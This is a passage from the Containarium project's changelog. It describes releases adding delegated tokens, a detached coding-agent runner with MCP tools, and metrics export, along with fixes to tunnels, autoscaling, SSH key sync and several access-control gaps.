- **Mint a token that acts FOR another subject** — `POST /v1/tokens/delegate`,
  `containarium token delegate` (containarium-cloud#1427). A service that
  fronts this API for end users presents its own credential on every call, so
  #1676's rule that an agent token is bounded by the caller's scopes binds
  nothing when that caller is a shared service account, and #1678's audit
  `actor` records the service rather than the person who asked.

  `act` is a JWT claim and never a header (#1677), so the fronting service
  cannot fix this itself: it holds no signing key, and handing it one would let
  it mint any identity at all. It asks the daemon to mint instead.

  Three invariants make that safe. Granted scopes are the **intersection** of
  the caller's with those requested, so an exchange can only narrow authority.
  `act` is built server-side from the authenticated caller and **wraps** the
  caller's existing chain, so a multi-hop delegation nests rather than
  flattening and `RootActor` still resolves to the human furthest from the
  leaf. And it is gated on a new `tokens:delegate` scope, deliberately not
  `tokens:write` — managing your own tokens and acting as another person are
  different capabilities.

  Unlike every other RPC, this one fails **closed** on a token carrying no
  scopes claim, whatever `CONTAINARIUM_STRICT_SCOPES` is set to. Elsewhere that
  claim is optional for backward compatibility (#1679) and safely so, because
  the token's own authority still bounds a read or a mutation. Here the
  caller's scopes *are* the ceiling being applied, and an absent claim would
  mean no ceiling.

### Fixed

- **Sentinel logged a bind failure on every tunnel connect and reconnect**
  (#1710, #1711). Any non-primary backend advertising the sentinel's HTTPS port
  tried to open a per-spot loopback listener there, which the ConnMux's
  wildcard listener on that port makes impossible. The exemption existed but
  only covered tunnel-promoted primaries. HTTPS for every backend already
  routes through `DialTunnel()` via the SNI router, so the listener was
  dead-on-arrival in all cases; the exemption now covers every backend, and the
  sentinel's configured `--https-port` is threaded through instead of relying
  on a promoted primary's `PublicPort` matching it by coincidence.

### Internal

- **A release tag whose changelog and version constant disagree with it now
  fails** (#1705). Two documented conventions that nothing enforced, each of
  which had already failed silently three times: a `CHANGELOG.md` missing the
  release it ships, and `pkg/version/version.go` left stale — 0.68, 0.69 and
  0.70 all shipped with the constant reading 0.67.0. Both are one grep. A
  failure here costs a re-tag; not checking costs a published release that
  misrepresents itself, which cannot be taken back.

## [0.71.0] - 2026-09-04

### Added

- **`containarium code` — run a coding agent ON a box, not on your laptop**
  (#1672, #1673, #1674). `code install` lands the Claude Code toolchain on a
  box you already use, credential delivered via the secrets store so no
  interactive login happens in a headless box. `code run` then starts the agent
  **detached** and streams its output back.

  It streams like a pipe but deliberately is not one: the run lives on the box
  with its output captured to a log, and the terminal is a *resumable reader*
  over that log. Close the laptop, lose wifi, Ctrl-C — the run continues, and
  `code attach` resumes **byte-exact**, nothing missing and nothing repeated.
  Verified live at 132,000 bytes across 25 forced mid-run disconnects.

- **`code_run` / `code_attach` / `code_status` / `code_stop` MCP tools**
  (#1698). The CLI verb shipped without an MCP counterpart, so an agent could
  create a box but not start a coding run on one. MCP is request/response, so
  these return a bounded output window plus `next_offset` — carrying that
  offset forward is what makes an agent's reconnect lossless, the same property
  the CLI gets from streaming. Scoped `code:write`: starting a run executes
  arbitrary code on the box.

- **Durable run records in `agent-box`** (#1672). A run's identity and outcome
  now persist beside its log, so a *different* agent-box instance — after a
  reconnect — can still answer "is it alive?" and "how did it end?". Records
  carry a boot id, so a PID the kernel may have reassigned across a reboot is
  never mistaken for a live run.

- **Runs record who authorized them** (#1699). A detached agent run holding a
  credential previously recorded who it ran *as*, never who *started* it.
  Deliberately caller-asserted and labelled as such everywhere it appears —
  agent-box has no authenticated context on either transport, so this is
  weaker evidence than an audit row and must not be read as equivalent.

### Fixed

- **A detached run's exit status is no longer lost when the connection drops**
  (#1693). The status was written by a goroutine inside agent-box, which dies
  with its SSH connection — so *every* detached run reported `unknown` forever,
  precisely the case durable records exist for. The child outlives the
  connection, so the child now records its own outcome. A run killed outright
  still reports `unknown`: an OOM must stay distinguishable from a clean exit.

- **Framed capture no longer kills the run it is streaming** (#1701).
  `--output-format stream-json` set `cmd.Stdout` to an `io.Writer` rather than
  an `*os.File`, so `os/exec` inserted a pipe and a copier goroutine inside
  agent-box; when the connection dropped, the child died of SIGPIPE on its next
  write. Framing moved to the child's side of the fork, so a framed run now
  survives a disconnect exactly as a combined one does.

- **`ssh-config sync` will not wipe a working config with a zero-host run**
  (#1695). Both the CLI and the MCP tool overwrote `~/.containarium/ssh_config`
  with an empty file — and reported success — when the control plane returned
  no containers. A zero-host result is far more often an expired credential or
  an enumeration failure than an empty fleet, so it is now refused without
  `--force`, the previous file is kept as `.bak`, and the write is atomic.

- **Agent-skill tokens are bounded by the dispatcher's own grant** (#1676).
  `RunAgentSkill` minted the skill manifest's `allowed_scopes` without
  intersecting them against the caller's, making `agents:run` a universal
  upgrade to any scope any installed skill declares.

- **mount-watchdog: recover a `containarium.service` left permanently dead by
  a mount-dependency failure** (#1317). A host that gates
  `containarium.service` on external/encrypted storage via
  `RequiresMountsFor=/var/lib/incus` inherits that directive's lack of retry
  semantics: a transient failure anywhere in the mount's own dependency chain
  (observed cause: a LUKS `.device` unit missing a udev "add" event) leaves
  the daemon `inactive (dead)` with zero journal entries for that boot and no
  alert. `deploy/mount-watchdog/` detects the signature (service enabled but
  inactive, mount not present), replays the incident's proven manual
  recovery (re-announce the device to udev, clear the affected units' failed
  state, restart), and logs an `ALERT` line if recovery itself fails — the
  same role `deploy/incus-watchdog/` plays for a different silent-failure
  class in `incusd`.

### Changed

- **Cross-tenant secret access now requires an explicitly granted scope.**
  Reading or writing *another* tenant's secrets needs the admin role **and**
  `secrets:read` / `secrets:write` stated on the token. The admin role alone no
  longer implies it.

  Two reasonable behaviors composed into an unintended one. `HasScope` treats an
  absent scopes claim as unrestricted — `token generate` without `--scopes` is
  documented that way — so the scope check could not deny such a token anything.
  And `AuthorizeTenant` short-circuits on the admin role, so the requested
  username was never compared against the caller. Together, a token minted
  `--roles admin` with no `--scopes` — the ordinary shape for an orchestrator,
  CI runner, or automation account — could call `GetSecret` for **any** tenant
  and receive the decrypted value. Envelope encryption does not help there: the
  daemon decrypts on demand for the caller.

  **Same-tenant access is unchanged**, including from unscoped tokens. That path
  is not the problem and is what every ordinary `containarium secrets` call
  uses, so narrowing it would break working deployments to no security end.

  **If you have automation that manages other tenants' secrets**, re-mint its
  token with `--scopes secrets:read` (or `secrets:write`, or both) alongside
  whatever else it needs. The denial names the missing scope and the flag.
  Automation that does *not* need cross-tenant secret access — most of it —
  should be left without the scope, which is the point.

  `HasScope`'s nil semantics are deliberately unchanged: flipping those globally
  would revoke every existing unscoped token across every RPC at once, a far
  larger blast radius than the one being closed.

### Fixed

- **Model-gateway tokens can now actually be revoked.** `MintToken` has always
  stamped a `jti` into every gateway token, but nothing consulted it:
  `VerifyToken` checked signature, issuer and expiry, and `handleModel` checked
  the provider and the allowed-model set. So an issued gateway token was good
  until its TTL ran out, with no kill-switch.

  That gap mattered most where the TTL is longest. A skill box's token lives 30
  minutes; a recipe box's lives a **year**, and that year was chosen on the
  stated assumption that revocation was the way to kill one early. It wasn't
  there.

  `handleModel` now checks the token's `jti` against a revocation list, after
  the provider check and before the real provider key is touched — so a revoked
  token never causes the key to be injected and never reaches the upstream. The
  daemon supplies the same jti store it already uses for platform JWTs; that
  store is issuer-agnostic, so `containarium token revoke --jti <id>` kills a
  gateway token with no new verb, RPC, or schema.

  The lookup **fails open**, matching the platform JWT path. The token's
  signature, issuer, expiry and provider binding are already checked when it
  runs, and the allowed-model ceiling is applied further down the same request,
  so a database outage degrades to exactly the protection that existed before
  this check rather than taking every tenant's model traffic down with the
  database. A daemon with no Postgres has no store to consult and logs a warning
  at startup saying its gateway tokens cannot be killed early.

## [0.67.0] - 2026-08-21

### Added

- **`connect` uses a short-lived SSH certificate when the server can sign one.**
  The MCP `connect` tool authorized a managed long-lived key on the box and
  dialed with it. That leaves a durable credential on every box an agent has
  ever touched, and those copies drift — after a host restart a box can be left
  with stale `authorized_keys` and no working login.

  Against a control plane that signs SSH certificates, `connect` now generates a
  throwaway keypair, has it signed for exactly that box, and uses a certificate
  that expires in minutes. Nothing is installed on the box, so nothing is left
  behind and nothing goes stale. The ephemeral key lives in a `0700` directory
  for the duration of the call and is removed when it returns.

  **Capability-detected, not configured.** A plain daemon has no signing
  endpoint, and a flag describing which kind of server you pointed at is a flag
  you will get wrong — so `connect` tries to issue and falls back to the managed
  key when the endpoint is absent. Existing deployments are unaffected. A server
  that *can* sign and then fails is surfaced rather than silently downgraded:
  falling back there would install a long-lived key to paper over a
  control-plane fault and never mention it.

- **Sentinel now self-checks its OWN proxy pipeline, not just the backend.**
  `healthCheckAll` only ever proved the backend was reachable. During a live
  incident the backend's health endpoint stayed up throughout a spot-instance
  restart, so the sentinel never left `PROXY` state — while its own
  ConnMux/dispatch pipeline had wedged: TCP connections were still accepted,
  but nothing downstream ever forwarded or responded, on every port (HTTPS,
  SSH). Cloudflare surfaced this as a 522 with no useful signal on which side
  was actually broken. Only a by-hand `systemctl restart` of the sentinel
  cleared it.

  A new background loop (`--self-check-failure-threshold`, default 3, 0
  disables) periodically probes the sentinel's own externally-facing HTTPS
  listener end-to-end and treats any consecutive run of unresponsive probes as
  a wedge, independent of what the backend health check reports. Past the
  threshold, the sentinel exits and lets systemd's existing `Restart=always`
  recreate it with fresh listener/dispatch state — the same fix that worked by
  hand, now automatic. Only armed in ConnMux/hybrid mode, where the incident
  occurred.

### Fixed

- **Container nodes on a nested host no longer advertise the host's capacity,
  which silently disabled autoscaling** (#1466). cadvisor derives node capacity
  from `/proc/cpuinfo` and `/proc/meminfo`, and on a nested Incus host — one
  whose own Incus creates the node containers — lxcfs masking does not reach the
  inner instance. A node limited to 2 cpu / 3GB advertised the outer host's
  8 cpu / 64GB. The scheduler packs pods against allocatable and
  cluster-autoscaler's fit simulation reads the same number, so pods were
  scheduled where they could not run and **scale-up never triggered**: no error,
  no event, just a cluster that never grew.

  The correction now depends on what the node itself reports, read from inside
  it after boot — the only vantage point that separates a nested host from a
  plain one, where lxcfs works and any reservation would exceed the node's whole
  capacity and stop kubelet starting (the failure #1456 removed). Excess over
  the requested size is reserved; no excess reserves nothing. A node whose
  `/proc` cannot be read fails the provision rather than proceeding
  uncorrected. VM nodes are untouched — they get their own kernel and report
  honestly.

  Fixed alongside it: a provision that failed *after* the instance was created
  left that instance behind, and the reconciler only recreates a **missing**
  node — so the orphan was never retried and never replaced, holding its full
  size while the cluster sat in error.

- **Scale-down is no longer undone by the reconciler, and a released node name
  can rejoin** (#1498). `DeleteNodes` destroyed the instance and lowered the
  group's target afterwards. The reconciler ticks every 15s and derives each
  group's desired minimum from that target, so a pass landing in between saw a
  group short of a target that still counted the node, and rebuilt the node the
  autoscaler had just drained.

  The rebuilt node reused the released name, which k3s refuses permanently: it
  stores a per-node password secret that outlives the Kubernetes Node object, so
  the new agent's fresh password never matched and the control plane answered
  `403 ... hash does not match` indefinitely. That node never registered —
  invisible to `kubectl`, absent from `cluster status` — while consuming its
  full size.

  The target is now lowered before anything is destroyed, node removal clears
  the k3s node-password secret, and the reconciler reads a cluster's desired
  state *after* observing the host rather than before. A removal that cannot
  clear the secret is reported as a distinct condition and recorded on the
  cluster's scale history rather than being retried or silently dropped.

- **`sync-accounts` restores every key from a container, not just the first**
  (#1477). Recovery read a container's `authorized_keys` and returned on the
  first valid line, so a box reachable by several keys — an operator key, a
  runner key, one per collaborator machine — came back authorizing exactly one,
  chosen by file order. Nothing reported the loss: the account existed, keysync
  exported it, sshpiper built a pipe, `containarium debug` reported a clean
  path, and whoever held one of the dropped keys was simply refused.

  Extraction now returns all keys in file order (de-duplicated), and the sync
  seeds the account with the first then authorizes the rest — the same
  seed-then-authorize-the-rest shape the create and collaborator paths already
  used. `containarium recover` had the identical truncation and is fixed with
  it. Per-account output now prints the key count, so a three-key box coming
  back with one is visible at the point of repair rather than at someone's next
  login; an account created whose extra keys could not all be authorized is
  reported as a distinct `Partial` outcome rather than being hidden in
  `Restored` or escalated to `Failed`.

- **`containarium debug` no longer recommends a flag that does not exist**
  (#1478). Its missing-host-user remediation printed
  `sync-accounts --user <name>`, but `sync-accounts` registered only
  `--dry-run` and `--force`, so the suggested command failed with
  `unknown flag: --user` — read by someone already locked out, following it
  literally, and inviting the conclusion that the diagnosis was wrong when only
  the remedy was mistyped.

  `--user` now exists and scopes the sweep to one container; without it the
  command still sweeps every container on the host, which the flag help now
  says out loud. `--user` naming a container that does not exist is an error
  rather than a silent "0 restored". The remediation list is also reordered to
  put the non-destructive repair first — it previously led with
  `delete && create`, i.e. destroy the box, for a fault where the container and
  its data are intact — and the destructive option is now labelled as such. A
  test asserts every command `debug` prints resolves and parses against the
  real cobra command tree, since these strings live in a different package from
  the flags they name. **That test immediately found two more
  broken hints of the same kind**, both of which would have failed the same way
  in front of a locked-out operator:

  - `containarium create <user> --ssh-keys <pubkey>` — the flag is `--ssh-key`
    and takes a path, not inline key material. Printed in two places.
  - `containarium start <user>` — no such top-level command; `start` is
    app-scoped (`containarium app start <app>`). The container verb is `wake`.

- **Sentinel `MemoryHigh` no longer sits below `MemoryMax` by default** (#1454,
  correcting #1350). A soft cap under the hard cap only helps if reclaim can
  make progress, and progress needs page cache or swap. The sentinel hosts have
  no swap and the #1349 burst is anonymous memory, so file cache is exhausted
  within minutes and reclaim has nothing left to evict: the cgroup parks between
  the two limits and is throttled indefinitely. It never reaches the cap, so
  `Restart=always` never fires and systemd keeps reporting `active (running)`
  while the process serves nothing.

  Measured on a production sentinel: `memory.events` `high=556267` with
  `oom_kill=0`, PSI `full avg300=86.10`, and `pgsteal`/`pgscan` of 3% — about 90
  minutes of total edge outage, ended by hand, where the OOM-and-restart path it
  replaced recovered in seconds. It surfaced as `Permission denied (publickey)`
  on every SSH attempt, because the stalled process could not open an upstream
  and sshpiper re-prompted until clients ran out of keys.

  `MemoryHigh` now defaults to `MemoryMax`, so there is no window to stall in;
  reclaim still runs at the threshold and the `high` counter still serves as an
  early signal. `containarium sentinel service install` refuses a `--memory-high`
  below `--memory-max` unless the host actually has swap, and reads an
  unreadable `/proc/meminfo` as "no swap" so an unverifiable host still gets the
  safe configuration.

- **Sentinel no longer tears down a backend's own reconnect (#769).** After a
  backend host reboots — a routine event when it runs on preemptible capacity
  — it reconnects its tunnel under the same spot id. `TunnelRegistry.Register`
  closes the previous yamux session in order to replace the entry, and that
  close woke the goroutine monitoring the OLD session, which then ran its
  ordinary disconnect cleanup against the registration that had just replaced
  it: proxy listeners closed, loopback alias removed, the spot unregistered,
  and `OnDisconnect` fired, which strips that backend's users out of the
  sshpiper config. The tunnel was up and healthy; nothing routed over it. SSH
  to that host's containers stayed broken until an operator restarted the
  sentinel by hand.

  Each registration now carries a generation, and every teardown step is
  conditional on that generation still being the current one — checked under
  the same lock as the mutation it guards, so a superseded watcher cannot race
  a fresh registration. A genuine disconnect is unaffected and still cleans up
  fully. A reconnect now re-keys on its own (keysync applies immediately on
  connect), so the manual `systemctl restart` workaround is no longer needed.

### Added

- **Live host load per backend in `list_backends` / `GET /v1/backends`** —
  `BackendInfo` gains a `host_load` block: 1/5/15-minute CPU load averages
  with the host's core count as the denominator, memory used vs total, disk
  used vs total, and the sample timestamp. Covers the local daemon and every
  healthy tunnel-connected peer, so BYOC hosts — which previously had no
  load signal anywhere in the product — report load like any other backend.
  Surfaced in `containarium backends list` / `backends get` (new CPU LOAD /
  MEM / DISK columns) and in the `list_backends` MCP tool.

  No new measurement or transport: `GetSystemInfo` already carried these
  figures and `ListBackends` already fetched it for the local backend and
  forwarded it to each peer — the projection into `BackendInfo` was the
  missing step, which is why capacity and committed sums were visible while
  actual load was not. This rides the peer fan-out rather than the
  per-container driver path, so it is independent of BYOC container-metrics
  work.

  `host_load` is **null, never zeroed**, when no usable sample exists (probe
  failed, peer unreachable). A host we could not measure must not render as
  an idle one — that indistinguishability is what made placement decisions
  blind. Used-byte figures are clamped to `[0, total]` because used and
  available come from separate probes and a skewed read could otherwise
  surface a negative "bytes in use".

## [0.66.0] - 2026-08-14

Scope is everything merged to `main` since v0.65.0 (2026-08-08): 97 commits,
no breaking changes.

Note: the `[Unreleased]` section above predates v0.62.0 and was not moved into
the v0.62.0-v0.65.0 releases when those were tagged. It is left untouched here
rather than being folded into this release, which would misattribute already
shipped work. See the tracking issue for reconstructing those four sections.

### Added

- **Per-tenant ZFS native encryption for container storage** (#1199). Dataset
  operations (#1230), pre-start / post-stop hooks (#1232), snapshot and
  rollback accounting under encryption (#1244, #1258), an explicit storage pool
  threaded through the create path (#1339, #1345), `EnsureTenantStorage`
  replacing the pre-create hook (#1346), and `--encrypted` now actually
  encrypting rather than being accepted and ignored (#1347, #1294).
  `--zfs-keys-dir` configures key custody (#1342). Verified against a real ZFS
  pool in CI, including that one tenant's key cannot open another tenant's data
  (#1241, #1242, #1243).

- **Tenant egress allowlists on the Kubernetes backend** (#1188). A tenant ACL
  compiles to a NetworkPolicy on top of the default-deny floor, refusing what
  it cannot express rather than silently narrowing it (#1260, #1261), with a
  reconciler wired into the daemon (#1263, #1264) and enforcement proven in the
  e2e lane under Calico (#1235, #1265, #1273).

- **Tenant secrets materialized into the box** (#1190) — delivered to the
  backend the box actually runs on (#1276), mounted into K8s boxes (#1274), and
  used to build the agent-box session environment (#1275).

- **SSH session audit on the Kubernetes backend** (#1189). Dropbear login lines
  are parsed into audit sessions (#1267) behind a backend-neutral session
  source (#1268, #1270, #1271).

- **Sentinel self-diagnostics** — an admin-gated `/debug/pprof/*` endpoint plus
  a `containarium sentinel pprof` CLI (#1352), and process-health series
  (`process_resident_memory_bytes`, `go_goroutines`, `process_open_fds`) on
  `/metrics` (#1351). Both exist because a ~18 MB/day leak (#1349) ran for 27
  days undetected and was OOM-killed before anything could profile it.

- **Durable agent and crew state** (#1182) — a crew-run store (#1316) and agent
  task queue (#1318) behind interfaces, with runs stranded RUNNING by a restart
  reconciled on startup (#1324).

- **Runner provisioning at organization scope**, and targeting a backend or
  pool (#1254, #1255). **Configurable incus storage pool** (#1252).

### Fixed

- **The tamper-evident audit chain never verified, and forked under load**
  (#1326).
- **Sentinel memory is now bounded by its unit** (#1350) — `MemoryHigh=35%` /
  `MemoryMax=50%` / `OOMPolicy=stop`, so a leak restarts one process instead of
  stalling the host. Daemon units get `MemoryAccounting=yes` and deliberately
  no cap.
- **Go 1.26.5 -> 1.26.6** (#1354), clearing 7 reachable standard-library
  vulnerabilities that were failing govulncheck on every pull request.
- Sentinel: re-assert the loopback alias when a spot reconnects (#1256),
  fast-retry a failed key/cert sync rather than waiting a full interval
  (#1236), verify the tunnel handshake before reporting a successful pool join
  (#1246), and bound the systemd restart rate while still retrying forever
  (#1233).
- `ContainerDataset` named a dataset that does not exist (#1335). Postgres run
  stores were never actually constructed (#1320). A crew run is now recorded
  while in flight and cloned in the store (#1298). The K8s network-policy
  reconciler stops on shutdown (#1302). Peers forward the whole create request
  rather than a hand-copied subset (#1249). The layer4 app is rebuilt after
  Caddy reverts to its stub (#1245). An alert severity that routes nowhere is
  rejected (#1304). The gateway emits the `stack` field the web UI already
  reads (#1323).

### Changed

- **Strong typing over magic strings** — a typed backup engine enum (#1157,
  #1303), a `SecretDelivery` enum (#1229), typed SSE payloads (#1310), a typed
  container list (#1309), and a real context on `FetchPeerPKI` (#1308).
- OpenTelemetry bumped to 1.45.0 / 0.70.0 (#1299); buf plugins pinned to
  v2.30.0 (#1297).

### Internal

- Stores are now exercised against a real Postgres rather than skipping
  unconditionally (#1300, #1322, #1325, #1327-#1331), an Incus-exercisable lane
  covers the daemon's `Create()` path (#1334), CI gates every PR rather than
  only those targeting `main` (#1237), and lint now covers code behind build
  tags (#1313). Sentinel tests no longer require `CAP_NET_ADMIN`, mutate the
  host, or bind ports the machine may already be using (#1278, #1279, #1301,
  #1306, #1307). Concrete backend hostnames anonymized in test fixtures
  (#1239).

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.65.0...v0.66.0

## [0.61.0] - 2026-07-27

### Added

- **Cloud metrics export now covers the platform domain, not just the
  host.** v0.60.0 shipped the export toggle and the host series; this
  round adds the groups that make an exported dashboard answer
  operational questions rather than just "is the box alive":
  a **heartbeat** series with a dead-man alert recipe, so the failure
  class where the host or daemon simply dies is caught by metric
  *absence* rather than going unnoticed (#1090); **API health** —
  requests and errors bucketed by `code_class` via grpc-gateway's own
  status mapping (#1092); **provisioning outcomes** — attempts,
  failures and duration keyed by `create`/`delete` (#1094);
  **connectivity** — healthy peer count plus each peer's tunnel
  up/down state, which is how a BYOC peer gets represented at all
  given it cannot export for itself (#1095); and **per-container**
  CPU/memory/disk/network series, the last unimplemented piece of the
  export design (#1098).

- **`containarium cloud enroll --adopt-foreign`** — acknowledges, in
  one explicit flag, that the host being enrolled already runs
  cloud-managed containers belonging to another organization. The
  control-plane half refuses such a host by default; this is the
  operator's deliberate override. Note the flag must be in operators'
  hands *before* the control-plane guard is deployed, since the guard
  fails closed and this is the only way past it (#1104).

- **`containarium doctor` now reports host security posture**, as its own
  advisory section alongside the existing capability checks. For BYOC the
  machine is the customer's, from an image we did not build, so "can this
  host run workloads" and "is it safe to run them here" are different
  questions — and until now only the first was ever asked. The new group
  covers data-volume encryption (dm-crypt), Secure Boot, auditd, sshd
  hardening (`PermitRootLogin` / `PasswordAuthentication`), unattended
  security upgrades, and whether the cloud metadata endpoint is reachable
  from the host. The daemon reports them to the control plane through the
  existing status probe, so a control plane records posture per host with
  no contract change.

  Two properties worth knowing. **A check that cannot gather evidence
  reports unmet, never a pass** — the point is to distinguish what we can
  attest from what we cannot, and a check that passed on no evidence would
  manufacture the assurance it is supposed to establish. So an ordinary
  unhardened host will show several unmet items, including ones that may
  well be fine (provider-managed disk encryption, for instance, is
  invisible from inside the guest and is reported as unobservable rather
  than absent). **Nothing here blocks anything**: posture checks are
  advisory, `doctor`'s exit code is unchanged, and the daemon's
  `self_check_ok` is still derived from the capability checks alone (#1106).

### Fixed

- **A resumed metrics export no longer re-emits under a placeholder
  identity.** A daemon that resumed export on restart published its
  host series as `backend_id="local", region=""` instead of its real
  identity, splitting the host across two `backend_id` streams and
  silently dropping it from any dashboard or alert keyed on
  `backend_id` — the failure was invisible precisely where it
  mattered. Export now waits until identity is wired (#1087).

- **A box is now SSH-reachable as soon as it reports RUNNING** — the
  sentinel learned about a box's SSH key only by polling each backend's
  `/authorized-keys` on a 2-minute ticker, so a box created just after a
  tick was RUNNING while sshpiper had no pipe for it and SSH answered
  `Permission denied (publickey)` for up to two minutes (~50s typical).
  Anything that trusted RUNNING as "ready" — CI, agents, the documented
  create→ssh flow — failed its first connection attempts. The daemon now
  calls a new HMAC-gated `POST /sentinel/keys/resync` whenever its
  host-side key set changes (container create/delete, `AddSSHKey`,
  `RemoveSSHKey`), and the sentinel re-pulls that backend's keys and
  rewrites the sshpiper routing table immediately. Concurrent resyncs for
  one backend coalesce on "a pull that started after this request
  arrived", which is guaranteed to include the caller's key — never a
  time-based skip, which is what would reintroduce the bug. The periodic
  sync is unchanged and remains the convergence backstop, so a lost or
  refused notification costs the old latency rather than reachability.
  Revoked keys likewise stop routing at revocation instead of up to two
  minutes later (#1100).

### Documentation

- Cloud-native metrics export: PRD for application-domain metrics
  (#1086), the platform-domain metric-group design (#1088), the
  committed GCM dashboard's platform group plus quickstart (#1096),
  the BYOC no-export posture with a corrected heartbeat claim (#1097),
  and a bare-VM quickstart carrying a real measured cost estimate
  (#1099).

### Security

- **The sentinel's peer proxy now requires authentication.**
  `/peer/<backend-id>/*` on the sentinel's binary-server port forwards to
  that backend's daemon, and was the only route on that mux registered
  with no middleware while every neighbouring `/sentinel/*` route was
  HMAC-gated. The backend-id namespace on a sentinel is flat and global,
  so anything able to reach that port could address every tunnel-joined
  backend the sentinel fronts, across all organizations — enumerating
  them and probing whatever each daemon exposes pre-auth. The daemon's
  own authentication still stood behind it, so this was a
  lateral-movement surface rather than an open door, but it is the layer
  meant to stop the probing. It is now gated by the sentinel **admin**
  secret, the same authority secret `/sentinel/tunnel-tokens` and
  `/sentinel/byoc-routes` already use. Rejections are also uniform now:
  an unknown backend id and a malformed path return a byte-identical 404
  that no longer echoes the requested id back, so an authorized caller
  cannot map a sentinel's backends by diffing error responses.

  **Operator action required before upgrading.** A sentinel with no
  `CONTAINARIUM_SENTINEL_ADMIN_SECRET` set now rejects every `/peer/`
  request with 401 — fail-closed, since a fail-open fallback would skip
  the fix precisely on the hosts whose operator never configured the
  secret. If a control plane drives tunnel-joined backends through this
  sentinel, set that secret **and** make sure the caller signs its
  `/peer/` requests before rolling this out; otherwise those backends
  become undrivable. The sentinel logs this loudly at startup when the
  secret is absent (#1105).


## [0.60.0] - 2026-07-23

### Added

- **Cloud-native metrics export (opt-in): toggle, provider enum, and
  credential probe** (#1069, PR #1075). New
  `containarium monitoring export enable|disable|status` CLI (with
  matching gRPC/REST endpoints and MCP tool) controlling opt-in export
  of host infra metrics to the host cloud's native monitoring. GCP is
  the MVP provider (typed `CloudMetricsProvider` enum, AWS reserved).
  Enabling synchronously probes Application Default Credentials with
  the monitoring-write scope and fails closed with a remediation hint —
  nothing is enabled or exported on a host without usable credentials.
  Disabled by default, reversible any time, no daemon restart required.
- **Host-level series now actually export to GCP Cloud Monitoring**
  (#1070, PR #1076). A dedicated OTel pipeline (separate from the
  daemon's internal VictoriaMetrics collector) pushes eight allowlisted
  host gauges — `containarium.host.cpu.load_1m/_5m/_15m`,
  `.memory.used_bytes/.total_bytes`, `.disk.used_bytes/.total_bytes`,
  and `.container.count` — every 60s as `workload.googleapis.com/*`
  series on the `gce_instance` monitored resource. Labels are
  restricted to `backend_id`/`hostname`/`region`; structurally no
  org/tenant identifiers. Export state persists in `daemon_config` and
  resumes automatically after a daemon restart (startup-ordering bug
  caught and fixed during live validation on a GCP backend).
  `monitoring export status` reports real health: last success time,
  last error, and failure count. Keeps host load visible and alertable
  from the provider's monitoring even when the host-local metrics
  stack is degraded.

### Internal

- Dependency bumps: `google.golang.org/grpc` 1.82.1 (#1046),
  `google.golang.org/api` 0.289.0 (#1048), `sigs.k8s.io/agent-sandbox`
  0.5.2 (#1047), `actions/setup-go` v7 (#1044), `actions/setup-python`
  v7 (#1045), `actions/setup-node` v7 (#1043).

## [0.59.2] - 2026-07-22

### Fixed

- **BYOC ingress listen-array fix (#733 follow-up), corrected.** v0.59.1's
  fix used a scoped `PUT .../listen`, which Caddy's admin API rejects with
  `409 key already exists` once that key already holds a value — so the
  listener was never actually added on any host past its first-ever
  provision. Caught live deploying v0.59.1 to a lab BYOC host. Switched to
  the same `getFullConfig`/`loadConfig` atomic-swap round trip already
  used elsewhere in this file (`EnableProxyProtocol`); every existing
  route survives untouched.

## [0.59.1] - 2026-07-22

### Fixed

- **BYOC ingress listener now actually appears on an already-provisioned
  host** (#733 follow-up). `EnsureServerConfig` treated an existing Caddy
  server config as fully done and never checked whether its listen array
  matched the configured set — a host that set
  `CONTAINARIUM_BYOC_INGRESS_ADDR` after its edge was already provisioned
  would restart, log that the ingress listener was enabled, and Caddy
  would silently keep listening on only `:80`/`:443`. Caught live during
  the #733 slice-4 rollout. Fixed with a scoped reconcile that adds only
  the missing listen entries without touching existing routes.
- **SSH host-key checking in `transfer.go` upgraded from
  insecure-ignore to accept-new`** (#1061); `go.mod` bumped to Go
  1.26.5.

## [0.59.0] - 2026-07-20

### Fixed

- **Internal peer service token now renews instead of expiring after 30
  days.** The daemon-to-peer admin token (used for peer metrics and the
  #1029 capacity-ranking probe) was minted once for the 30-day maximum
  and held forever; a daemon running longer than a month then silently
  `401`'d every internal peer call — the same silent-credential-death
  shape as the BYOC driver-token expiry (#903). A shared renewing token
  source now re-mints ahead of expiry, which also shrinks a leaked
  internal token's useful life from a month to an hour.

### Added

- **Opt-in capacity-aware pool placement** (#1029). When a pool create
  has no explicit backend, `--placement-cpu-aware` routes it to the
  least CPU-committed healthy peer (committed cores / physical cores)
  instead of an arbitrary first-healthy one, spreading load before the
  admission gate has to refuse it. The daemon caches each peer's
  commitment on the existing 30s discovery cadence (no per-create
  round-trip); peers whose capacity isn't known yet fall back to
  first-healthy. Off by default; the local-backend preference is
  unchanged. Env `CONTAINARIUM_PLACEMENT_CPU_AWARE`; see
  `docs/CPU-CAPACITY-ADMISSION.md`.
- **Opt-in CPU capacity admission** (#1029). A daemon can now refuse a
  container create that would push its host's committed cores past
  `physical_cores × --cpu-overcommit-factor`, closing the gap where a
  host could accept far more committed CPU than it physically has and
  let one tenant starve its co-located neighbours. Off by default
  (`factor = 0`); `--cpu-overcommit-enforce` gates whether an enabled
  check rejects (gRPC `ResourceExhausted`) or is advisory (logs what it
  would reject, for observe-first rollout). The gate is per-host and
  composes with pools — a peer-routed create is admitted by the target
  peer's own daemon — excludes core-infra and the tenant being
  recreated, and fails open if host capacity can't be read. Env
  fallbacks `CONTAINARIUM_CPU_OVERCOMMIT_FACTOR` /
  `CONTAINARIUM_CPU_OVERCOMMIT_ENFORCE`; see `docs/CPU-CAPACITY-ADMISSION.md`.

## [0.58.0] - 2026-07-20

### Fixed

- **A delete racing an in-flight async create no longer manufactures a
  fake "Async creation failed"** (#1035). Provisioning runs for minutes,
  so a delete frequently lands mid-run and pulls the instance out from
  under the creating goroutine; the resulting `Instance not found` was
  logged as a creation failure, indistinguishable in the journal from a
  genuine one. (During one incident investigation this manufactured at
  least eight false "confirmations" of an already-fixed bug.) The delete
  now claims the pending creation, which logs a single unambiguous
  cancellation line, drops out of the `CREATING`/`PROVISIONING` state
  Get/List report, and reaps the box if the creation happened to finish
  after its own delete. Genuine failures still surface as `ERROR`.
- **Delete-cascade tolerates a live SSH session when removing the host
  user** (#1035). `userdel: user X is currently used by process N` left
  an orphaned account until the reaper's next tick; the box is already
  gone at that point, so the remaining session is terminated and
  `userdel` retried once. Every other `userdel` failure is unchanged.
- **CPU limits are now a hard CFS quota, not a soft scheduler share**
  (#1034, completing #1029). `limits.cpu.allowance` was emitted as a
